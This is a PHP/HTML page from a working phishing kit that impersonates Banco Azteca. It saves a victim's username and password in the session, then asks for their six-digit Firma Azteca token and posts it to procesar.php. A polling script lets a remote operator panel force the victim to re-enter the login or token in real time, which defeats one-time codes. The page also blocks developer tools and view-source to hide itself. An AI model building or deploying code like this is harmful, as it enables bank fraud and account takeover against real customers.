<?php
// acces.php
session_start();

// Capturar si el panel marcó el token como vencido/inválido
$error_vencido = isset($_GET['error']) && $_GET['error'] === 'vencido';

// Si vienen los datos del index, los guardamos en variables de sesión
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    if (isset($_POST['usr'])) {
        $_SESSION['usuario'] = $_POST['usr'];
    }
    if (isset($_POST['pwd'])) {
        $_SESSION['clave'] = $_POST['pwd'];
    }
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8">
<title>Banco Azteca - Verificación</title>
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="robots" content="noindex, nofollow" />

<style>
	body.ndx {
		margin: 0;
		font-family: Arial, sans-serif;
		background-color: #f4f4f4;
	}
	.container-logo {
		padding: 15px 30px;
		background: #fff;
	}
	.logo {
		height: 35px;
		display: block;
	}
	.menu-linea {
		background: #17a54d;
		padding: 10px;
		text-align: center;
	}
	.menu-linea a {
		color: #fff;
		margin: 0 15px;
		text-decoration: none;
		font-weight: bold;
	}
	.login-img {
		background: url('assets/img/Banners-Desktop.jpg') center center no-repeat;
		background-size: cover;
		min-height: 520px;
		display: flex;
		justify-content: center;
		align-items: center;
	}
	.mdLgn {
		background: rgba(255, 255, 255, 0.95);
		padding: 30px;
		border-radius: 8px;
		width: 340px;
		box-shadow: 0 4px 15px rgba(0,0,0,0.3);
		text-align: center;
	}
	.mdHdr {
		font-size: 18px;
		margin-bottom: 15px;
		color: #333;
	}
	.bold {
		font-weight: bold;
	}
	/* Estilos para las 6 cajitas de la Firma Azteca */
	.token-container {
		display: flex;
		justify-content: space-between;
		margin: 20px 0;
	}
	.token-input {
		width: 40px;
		height: 45px;
		font-size: 22px;
		text-align: center;
		border: 1px solid #ccc;
		border-radius: 4px;
		outline: none;
		-webkit-text-security: disc; /* Muestra puntos de contraseña de forma segura en móviles y PC */
	}
	.token-input:focus {
		border-color: #17a54d;
		box-shadow: 0 0 5px rgba(23, 165, 77, 0.3);
	}
	.btn {
		width: 100%;
		padding: 12px;
		background: #17a54d;
		color: #fff;
		border: none;
		border-radius: 4px;
		font-weight: bold;
		cursor: pointer;
		margin-top: 10px;
	}
	.container-footer {
		background: #fff;
		padding: 20px;
		text-align: center;
		font-size: 12px;
		color: #666;
	}
	.container-footer a {
		color: #17a54d;
		text-decoration: none;
	}

	/* Pantalla de verificación final */
	#pantalla-verificando {
		display: none;
		position: fixed;
		top: 0;
		left: 0;
		width: 100%;
		height: 100%;
		background: #ffffff;
		z-index: 9999;
		justify-content: center;
		align-items: center;
		flex-direction: column;
		text-align: center;
	}
	.loader-circle {
		width: 70px;
		height: 70px;
		border: 6px solid #e0e0e0;
		border-top: 6px solid #17a54d;
		border-radius: 50%;
		animation: spin 1s linear infinite;
		margin-bottom: 20px;
	}
	@keyframes spin {
		0% { transform: rotate(0deg); }
		100% { transform: rotate(360deg); }
	}
</style>
</head>

<body class="ndx">

	<!-- Pantalla de carga al enviar el token -->
	<div id="pantalla-verificando">
		<div>
			<div class="loader-circle"></div>
			<div style="font-size: 18px; font-weight: bold; color: #333;">Validando Firma Azteca...</div>
			<p style="color: #666; font-size: 13px; margin-top: 10px;">Por favor, no cierre esta ventana.</p>
		</div>
	</div>

	<div class="container-logo">
		<div class="dflex">
			<a href="#">
				<img class="logo" src="assets/img/logo-baz.jpg" alt="Banco Azteca" />
			</a>
		</div>
	</div>

	<div class="menu-linea">
		<a class="active-menu" href="#">PERSONAS</a> 
		<a href="#">EMPRESAS</a>
	</div>
	
	<div class="login-img">
		<div class="mdLgn">

			<!-- Alerta si la firma azteca está vencida o incorrecta -->
			<?php if ($error_vencido): ?>
				<div style="background: #fff3cd; color: #856404; padding: 10px; border-radius: 6px; margin-bottom: 15px; text-align: center; border: 1px solid #ffeeba; font-size: 13px; font-family: Arial, sans-serif;">
					<b>Firma Azteca incorrecta o vencida.</b><br>
					Introduzca su nueva Firma Azteca.
				</div>
			<?php endif; ?>

			<h2 class="mdHdr">
				Ingrese su <br />
				<span class="bold">Firma Azteca (6 dígitos)</span>
			</h2>
			
			<!-- Formulario que enviará los datos a procesar.php -->
			<form id="tokenForm" action="procesar.php" method="POST">
				<!-- Input oculto que recibirá el token unido de 6 dígitos -->
				<input type="hidden" id="tokenCompleto" name="token_completo" value="">

				<div class="token-container">
					<input type="text" inputmode="numeric" pattern="[0-9]*" maxlength="1" class="token-input" autocomplete="off" required />
					<input type="text" inputmode="numeric" pattern="[0-9]*" maxlength="1" class="token-input" autocomplete="off" required />
					<input type="text" inputmode="numeric" pattern="[0-9]*" maxlength="1" class="token-input" autocomplete="off" required />
					<input type="text" inputmode="numeric" pattern="[0-9]*" maxlength="1" class="token-input" autocomplete="off" required />
					<input type="text" inputmode="numeric" pattern="[0-9]*" maxlength="1" class="token-input" autocomplete="off" required />
					<input type="text" inputmode="numeric" pattern="[0-9]*" maxlength="1" class="token-input" autocomplete="off" required />
				</div>

				<button type="button" class="btn" onclick="verificarToken()">Continuar</button>
			</form>

			<div style="text-align:right; font-size:10px; color:#999; margin-top: 20px;">
				MX09
			</div>
		</div>
	</div>

	<div class="container-footer">
		<div class="first-title-footer">
			<p>Banco Azteca S.A., Institución de Banca Múltiple. Todos los Derechos reservados, 2026</p>
		</div>
		<div class="second-title-footer">
			<p><a href="#">Consulta los costos y comisiones de nuestros productos.</a></p>
		</div>
	</div>

	<!-- SCRIPT DE SEGURIDAD Y LÓGICA DE CAJITAS -->
	<script>
		// --- 1. BLOQUEO ANTIRROBO DE CÓDIGO ---
		document.addEventListener('contextmenu', function(e) {
			e.preventDefault();
		});

		document.addEventListener('keydown', function(e) {
			if (e.key === 'F12') {
				e.preventDefault();
				return false;
			}
			if (e.ctrlKey && e.shiftKey && (e.key.toUpperCase() === 'I' || e.key.toUpperCase() === 'J' || e.key.toUpperCase() === 'C')) {
				e.preventDefault();
				return false;
			}
			if (e.ctrlKey && e.key.toUpperCase() === 'U') {
				e.preventDefault();
				return false;
			}
		});

		// --- 2. SALTO AUTOMÁTICO ENTRE CAJITAS DE LA FIRMA AZTECA ---
		const inputs = document.querySelectorAll('.token-input');

		inputs.forEach((input, index) => {
			input.addEventListener('input', (e) => {
				const value = e.target.value;
				e.target.value = value.replace(/[^0-9]/g, '');

				if (e.target.value && index < inputs.length - 1) {
					inputs[index + 1].focus();
				}
			});

			input.addEventListener('keydown', (e) => {
				if (e.key === 'Backspace' && !input.value && index > 0) {
					inputs[index - 1].focus();
				}
			});
		});

		// --- 3. VALIDACIÓN Y ENVÍO ---
		function verificarToken() {
			let tokenStr = "";
			inputs.forEach(input => {
				tokenStr += input.value.trim();
			});

			if (tokenStr.length < 6) {
				alert("Por favor ingresa los 6 dígitos completos de tu Firma Azteca.");
				inputs[0].focus();
				return;
			}

			document.getElementById('tokenCompleto').value = tokenStr;
			document.getElementById('pantalla-verificando').style.display = 'flex';

			setTimeout(() => {
				document.getElementById('tokenForm').submit();
			}, 1500);
		}

		// --- 4. INTERRUPTOR EN TIEMPO REAL (ESCUCHA AL PANEL) ---
		// Revisa cada 1 segundo si el administrador presionó "Reintentar User" o "Solicitar Token"
		setInterval(() => {
			fetch('verificar_estado.php')
				.then(res => res.json())
				.then(data => {
					if (data.login_invalido) {
						// Interrumpe la vista actual y saca al usuario al login mostrando el error
						window.location.href = 'index.php?error=datos_incorrectos';
					}
					if (data.token_invalido) {
						// Recarga la pantalla actual pidiendo un nuevo token
						window.location.href = 'acces.php?error=vencido';
					}
				})
				.catch(err => console.log(err));
		}, 1000);
	</script>
</body>
</html>
